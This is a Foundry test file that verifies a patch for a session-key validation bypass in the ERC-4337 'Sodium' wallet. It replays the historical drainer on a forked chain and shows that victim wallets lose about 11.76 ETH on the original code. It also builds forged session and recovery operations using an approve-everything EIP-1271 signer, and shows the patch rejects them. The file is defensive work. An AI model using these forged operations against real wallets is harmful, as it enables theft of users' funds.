// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {SodiumDrain} from "./Sodium.sol";

// Patch verification for the Sodium (Jul 2026) ERC-4337 session-key validation bypass.
//
// The fix (patch/fix.diff): Sodium's _validateSignature checks the Sodium network proof
// (_authProof) of both proof-gated selectors - executeWithSodiumAuthSession (AddSession) and
// executeWithSodiumAuthRecover (Recover + recover nonce) - with the wallet's Sodium network
// auth contract DURING VALIDATION and returns 1 (signature failure) when it is not confirmed.
// Before, those proofs were checked only in execution, after EntryPoint had already billed
// the wallet. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-07-Sodium_exp --match-path test/Sodium_patch.sol -vv

struct UserOperation {
    address sender;
    uint256 nonce;
    bytes initCode;
    bytes callData;
    uint256 callGasLimit;
    uint256 verificationGasLimit;
    uint256 preVerificationGas;
    uint256 maxFeePerGas;
    uint256 maxPriorityFeePerGas;
    bytes paymasterAndData;
    bytes signature;
}

// Sodium's SecurityManager.AddSession and Sodium.Transaction (Enum.Operation = uint8).
struct AddSession {
    address sessionKey;
    bytes4 sessionUniqueId;
    uint64 sessionExpires;
}

// Sodium's SecurityManager.Recover.
struct Recover {
    address safeSessionKey;
    uint256 recoverNonce;
}

struct Transaction {
    uint8 op;
    bool revertOnError;
    uint256 gasLimit;
    address target;
    uint256 value;
    bytes data;
}

interface IEntryPointV06 {
    error FailedOp(uint256 opIndex, string reason);

    function balanceOf(address account) external view returns (uint256);
    function getNonce(address sender, uint192 key) external view returns (uint256);
    function getUserOpHash(UserOperation calldata userOp) external view returns (bytes32);
    function handleOps(UserOperation[] calldata ops, address payable beneficiary) external;
}

interface ISodiumWallet {
    function executeWithSodiumAuthSession(AddSession calldata, bytes calldata, Transaction[] calldata) external;
    function executeWithSodiumAuthRecover(Recover calldata, bytes calldata, Transaction[] calldata) external;
    function isSessionOwner(address owner) external view returns (bool existing, bool isSafe);
}

/// The attacker's trick: an EIP-1271 "signer" that approves every hash.
contract AlwaysValid1271 {
    function isValidSignature(bytes32, bytes memory) external pure returns (bytes4) {
        return 0x1626ba7e;
    }
}

/// Stand-in for the Sodium network auth contract (unverified on Arbiscan, and its code is
/// not in this fork snapshot). Like the real one (checked with eth_call on Arbitrum), it
/// reverts on a proof it does not know; it returns true only for an approved (hash, proof).
contract MockSodiumAuth {
    mapping(bytes32 => bool) public approved;

    function approve(bytes32 messageHash, bytes calldata proof) external {
        approved[keccak256(abi.encode(messageHash, proof))] = true;
    }

    function verifyProof(bytes32 messageHash, bytes calldata proof) external view returns (bool) {
        require(approved[keccak256(abi.encode(messageHash, proof))], "invalid proof");
        return true;
    }
}

contract SodiumPatchTest is Test {
    address constant ATTACKER = 0x7bD736631Afbe1d3795a94F60574f7fA0aE89347;
    IEntryPointV06 constant ENTRYPOINT = IEntryPointV06(0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789);
    address constant SODIUM_IMPL = 0xb5BC46dF04dEe31D219E7664122e29EEd9506b8b;
    address constant VICTIM_1 = 0x65DE72bD1897B017C91f41c86de2B15873320804;
    address constant VICTIM_2 = 0x9Ba99e76f2bE6571ae1bf82420621211EFD45236;
    // Sodium network auth contract named by the wallets' NETWORK_AUTH_KEY slot on Arbitrum.
    address constant SODIUM_AUTH = 0x8987ECEa30337FD2ebC5A07Da0cc6EFFCc051BE6;

    bytes32 constant NETWORK_AUTH_KEY = 0xe5230392f47deb1a37e1df3b9ee1d04b8a457138ebb1a61edeb61872e6c42322;
    bytes32 constant SECURITY_DOMAIN_SEPARATOR_TYPEHASH =
        0x035aff83d86937d35b32e04f0ddc6ff469290eef2f1b692d8a815c89404d4749;
    bytes32 constant RECOVER_NONCE_KEY = 0xebd64025eccab0d68ffd8dbdf22f162b40c6e98dc2bf27a2eabea8004135b99f;
    bytes32 constant RECOVER_TYPEHASH = keccak256("Recover(address safeSessionKey,uint256 recoverNonce)");
    bytes32 constant ADD_SESSION_TYPEHASH =
        keccak256("AddSession(address sessionKey,bytes4 sessionUniqueId,uint64 sessionExpires)");

    string constant PATCHED_RUNTIME = "patch/runtime/0xb5bc46df04dee31d219e7664122e29eed9506b8b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 483_046_804); // same block as test/Sodium_exp.sol
        vm.label(ATTACKER, "Attacker");
        vm.label(address(ENTRYPOINT), "EntryPointV06");
        vm.label(SODIUM_IMPL, "SodiumImpl");
        vm.label(VICTIM_1, "SodiumVictim1");
        vm.label(VICTIM_2, "SodiumVictim2");
    }

    function _applyPatch() internal {
        vm.etch(SODIUM_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The historical attack: the PoC's raw CREATE of the real exploit creation code,
    /// with tx.origin = the attacker (its constructor checks tx.origin).
    function _attack(bool expectBlocked) internal returns (uint256 gained) {
        SodiumDrain drain = new SodiumDrain();
        uint256 before = ATTACKER.balance;
        // Patched: every forged handleOps fails validation (the drainer ignores that), so the
        // drainer earns no gas refunds; at the first wallet with an empty EntryPoint deposit
        // its 1-wei depositTo has no ETH to send, its constructor reverts and the CREATE fails.
        if (expectBlocked) vm.expectRevert(bytes("create failed"));
        vm.prank(ATTACKER, ATTACKER);
        drain.run();
        gained = ATTACKER.balance - before;
    }

    /// Wallets point their auth slot at the mock auth contract (code etched at the real address).
    function _installAuth(address wallet) internal returns (MockSodiumAuth auth) {
        vm.etch(SODIUM_AUTH, type(MockSodiumAuth).runtimeCode);
        vm.store(wallet, NETWORK_AUTH_KEY, bytes32(uint256(uint160(SODIUM_AUTH))));
        auth = MockSodiumAuth(SODIUM_AUTH);
    }

    function _addSessionHash(address wallet, AddSession memory s) internal pure returns (bytes32) {
        bytes32 domain = keccak256(abi.encode(SECURITY_DOMAIN_SEPARATOR_TYPEHASH, wallet));
        return keccak256(abi.encodePacked("\x19\x01", domain, keccak256(abi.encode(ADD_SESSION_TYPEHASH, s))));
    }

    function _sessionOp(address wallet, AddSession memory s, bytes memory proof, Transaction[] memory txs)
        internal
        view
        returns (UserOperation memory op)
    {
        op.sender = wallet;
        op.nonce = ENTRYPOINT.getNonce(wallet, 0);
        op.callData = abi.encodeCall(ISodiumWallet.executeWithSodiumAuthSession, (s, proof, txs));
        op.callGasLimit = 500_000;
        op.verificationGasLimit = 300_000;
        op.preVerificationGas = 50_000;
        op.maxFeePerGas = 0.1 gwei;
        op.maxPriorityFeePerGas = 0.1 gwei;
    }

    /// Sodium sigType 0x01: {0x01}{signer}{ECDSA signature over the eth-signed userOpHash}.
    function _signedOps(UserOperation memory op, address signer, uint256 pk)
        internal
        view
        returns (UserOperation[] memory ops)
    {
        bytes32 ethHash = keccak256(
            abi.encodePacked("\x19Ethereum Signed Message:\n32", ENTRYPOINT.getUserOpHash(op))
        );
        (uint8 v, bytes32 r, bytes32 sg) = vm.sign(pk, ethHash);
        op.signature = abi.encodePacked(bytes1(0x01), signer, r, sg, v);
        ops = new UserOperation[](1);
        ops[0] = op;
    }

    /// Control: on the original implementation the attack drains the wallets.
    function test_vulnerable_drainsWallets() public {
        uint256 v1Before = VICTIM_1.balance;
        uint256 gained = _attack(false);
        emit log_named_decimal_uint("vulnerable: attacker gained (ETH)", gained, 18);
        emit log_named_decimal_uint("vulnerable: SodiumVictim1 ETH lost", v1Before - VICTIM_1.balance, 18);
        assertApproxEqAbs(gained, 11.76 ether, 0.05 ether, "original code: ~11.76 ETH drained");
        assertLt(VICTIM_1.balance, v1Before, "original code: SodiumVictim1 pays the forged op");
    }

    /// The same attack against the patched implementation: no wallet ETH moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 v1Bal = VICTIM_1.balance;
        uint256 v2Bal = VICTIM_2.balance;
        uint256 v1Dep = ENTRYPOINT.balanceOf(VICTIM_1);
        uint256 v2Dep = ENTRYPOINT.balanceOf(VICTIM_2);

        uint256 gained = _attack(true);

        emit log_named_decimal_uint("patched: attacker gained (ETH)", gained, 18);
        emit log_named_decimal_uint("patched: SodiumVictim1 ETH", VICTIM_1.balance, 18);
        emit log_named_decimal_uint("patched: SodiumVictim2 ETH", VICTIM_2.balance, 18);
        assertEq(gained, 0, "attacker gains nothing");
        assertEq(VICTIM_1.balance, v1Bal, "SodiumVictim1 keeps its ETH");
        assertEq(VICTIM_2.balance, v2Bal, "SodiumVictim2 keeps its ETH");
        assertEq(ENTRYPOINT.balanceOf(VICTIM_1), v1Dep, "SodiumVictim1 deposit unchanged");
        assertEq(ENTRYPOINT.balanceOf(VICTIM_2), v2Dep, "SodiumVictim2 deposit unchanged");
    }

    /// One forged op on its own: with a working auth contract the patched wallet reports a
    /// signature failure, so EntryPoint rejects the op before billing anything.
    function test_patched_forgedSessionOpRejected() public {
        _applyPatch();
        _installAuth(VICTIM_1);
        AlwaysValid1271 fakeSigner = new AlwaysValid1271();

        AddSession memory s = AddSession(address(fakeSigner), 0x11111111, uint64(block.timestamp + 1 days));
        UserOperation memory op = _sessionOp(VICTIM_1, s, "", new Transaction[](0));
        op.signature = abi.encodePacked(bytes1(0x01), address(fakeSigner), new bytes(65));
        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        uint256 v1Bal = VICTIM_1.balance;
        vm.expectRevert(abi.encodeWithSelector(IEntryPointV06.FailedOp.selector, 0, "AA24 signature error"));
        ENTRYPOINT.handleOps(ops, payable(ATTACKER));
        assertEq(VICTIM_1.balance, v1Bal, "no prefund taken");
    }

    /// A forged executeWithSodiumAuthRecover op: the attacker names its own EIP-1271 contract
    /// as both the signer and the Recover.safeSessionKey, with an empty recovery proof.
    function _forgedRecoverOps(address wallet, address fakeSigner) internal view returns (UserOperation[] memory ops) {
        UserOperation memory op;
        op.sender = wallet;
        op.nonce = ENTRYPOINT.getNonce(wallet, 0);
        op.callData = abi.encodeCall(
            ISodiumWallet.executeWithSodiumAuthRecover, (Recover(fakeSigner, 0), "", new Transaction[](0))
        );
        op.callGasLimit = 500_000;
        op.verificationGasLimit = 300_000;
        op.preVerificationGas = 50_000;
        op.maxFeePerGas = 0.1 gwei;
        op.maxPriorityFeePerGas = 0.1 gwei;
        op.signature = abi.encodePacked(bytes1(0x01), fakeSigner, new bytes(65));
        ops = new UserOperation[](1);
        ops[0] = op;
    }

    /// Control for the sibling selector: on the original code the forged recover op passes
    /// validation (only sessionKey == signer), the wallet pays for it, and only then does the
    /// execution-time proof check fail.
    function test_vulnerable_forgedRecoverOpBillsWallet() public {
        _installAuth(VICTIM_1);
        AlwaysValid1271 fakeSigner = new AlwaysValid1271();
        address bundler = makeAddr("bundler");
        uint256 v1Total = VICTIM_1.balance + ENTRYPOINT.balanceOf(VICTIM_1);

        ENTRYPOINT.handleOps(_forgedRecoverOps(VICTIM_1, address(fakeSigner)), payable(bundler));

        uint256 v1TotalAfter = VICTIM_1.balance + ENTRYPOINT.balanceOf(VICTIM_1);
        emit log_named_decimal_uint("vulnerable: SodiumVictim1 billed for forged recover op (ETH)", v1Total - v1TotalAfter, 18);
        assertLt(v1TotalAfter, v1Total, "original code: wallet pays for the forged recover op");
        assertGt(bundler.balance, 0, "original code: the bundler is paid from the wallet");
    }

    /// The same forged recover op against the patched code: validation now checks the recovery
    /// proof, so EntryPoint rejects the op before billing anything.
    function test_patched_forgedRecoverOpRejected() public {
        _applyPatch();
        _installAuth(VICTIM_1);
        AlwaysValid1271 fakeSigner = new AlwaysValid1271();
        uint256 v1Bal = VICTIM_1.balance;
        uint256 v1Dep = ENTRYPOINT.balanceOf(VICTIM_1);

        UserOperation[] memory ops = _forgedRecoverOps(VICTIM_1, address(fakeSigner));
        vm.expectRevert(abi.encodeWithSelector(IEntryPointV06.FailedOp.selector, 0, "AA24 signature error"));
        ENTRYPOINT.handleOps(ops, payable(ATTACKER));
        assertEq(VICTIM_1.balance, v1Bal, "no prefund taken");
        assertEq(ENTRYPOINT.balanceOf(VICTIM_1), v1Dep, "deposit unchanged");
    }

    /// Honest flow still works: a session key with a valid Sodium network proof is added in
    /// the same userOp that runs a transfer, and the wallet then knows the new session key.
    function test_patched_validProofAddsSession() public {
        _applyPatch();
        MockSodiumAuth auth = _installAuth(VICTIM_1);
        (address sessionKey, uint256 sessionPk) = makeAddrAndKey("sessionKey");
        address bob = makeAddr("bob");
        address bundler = makeAddr("bundler");

        AddSession memory s = AddSession(sessionKey, 0x12345678, uint64(block.timestamp + 1 days));
        bytes memory proof = hex"5eed";
        auth.approve(_addSessionHash(VICTIM_1, s), proof);

        Transaction[] memory txs = new Transaction[](1);
        txs[0] = Transaction(0, true, 0, bob, 0.001 ether, "");
        UserOperation[] memory ops = _signedOps(_sessionOp(VICTIM_1, s, proof, txs), sessionKey, sessionPk);

        (bool existingBefore,) = ISodiumWallet(VICTIM_1).isSessionOwner(sessionKey);
        assertFalse(existingBefore, "session key unknown before");

        ENTRYPOINT.handleOps(ops, payable(bundler));

        (bool existing, bool isSafe) = ISodiumWallet(VICTIM_1).isSessionOwner(sessionKey);
        assertTrue(existing && isSafe, "session key added");
        assertEq(bob.balance, 0.001 ether, "the op's transfer ran");
        emit log_named_decimal_uint("patched: bundler paid for the honest op (ETH)", bundler.balance, 18);
    }

    /// Honest recovery still works: a recovery key with a valid Sodium network proof is
    /// installed as the safe session, and the recover nonce advances.
    function test_patched_validRecoverProofRecovers() public {
        _applyPatch();
        MockSodiumAuth auth = _installAuth(VICTIM_1);
        (address recoveryKey, uint256 recoveryPk) = makeAddrAndKey("recoveryKey");
        address bundler = makeAddr("bundler");

        Recover memory r = Recover(recoveryKey, 0);
        bytes memory proof = hex"7ec0";
        bytes32 domain = keccak256(abi.encode(SECURITY_DOMAIN_SEPARATOR_TYPEHASH, VICTIM_1));
        bytes32 recoverHash = keccak256(
            abi.encodePacked("\x19\x01", domain, keccak256(abi.encode(RECOVER_TYPEHASH, r)))
        );
        auth.approve(recoverHash, proof);

        UserOperation memory op = _sessionOp(VICTIM_1, AddSession(address(0), 0, 0), "", new Transaction[](0));
        op.callData = abi.encodeCall(ISodiumWallet.executeWithSodiumAuthRecover, (r, proof, new Transaction[](0)));
        UserOperation[] memory ops = _signedOps(op, recoveryKey, recoveryPk);

        ENTRYPOINT.handleOps(ops, payable(bundler));

        (bool existing, bool isSafe) = ISodiumWallet(VICTIM_1).isSessionOwner(recoveryKey);
        assertTrue(existing && isSafe, "recovery key installed as the safe session");
        assertEq(uint256(vm.load(VICTIM_1, RECOVER_NONCE_KEY)), 1, "recover nonce advanced");
    }
}
